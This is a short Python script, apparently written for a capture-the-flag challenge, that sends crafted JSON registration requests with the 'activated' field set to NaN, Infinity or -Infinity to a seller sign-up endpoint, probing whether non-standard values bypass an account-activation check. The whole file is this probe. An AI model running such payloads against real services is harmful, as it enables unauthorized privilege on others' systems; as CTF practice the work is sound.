import requests

BASE_URL = "http://k23cb3ed9be5ca4145b79cab0f5dab33a.playat.flagyard.com"

nan_payloads = [
    '{"username": "nan_user1", "password": "pass", "bio": "bio", "activated": NaN}',
    '{"username": "nan_user2", "password": "pass", "bio": "bio", "activated": Infinity}',
    '{"username": "nan_user3", "password": "pass", "bio": "bio", "activated": -Infinity}'
]

headers = {"Content-Type": "application/json"}

print("=== TESTING NaN & Infinity FOR ACTIVATED ===")
for payload in nan_payloads:
    r = requests.post(f"{BASE_URL}/register/seller", data=payload.encode('utf-8'), headers=headers)
    print(f"Payload: {payload} -> Status: {r.status_code}, Body: {r.text[:120]}")
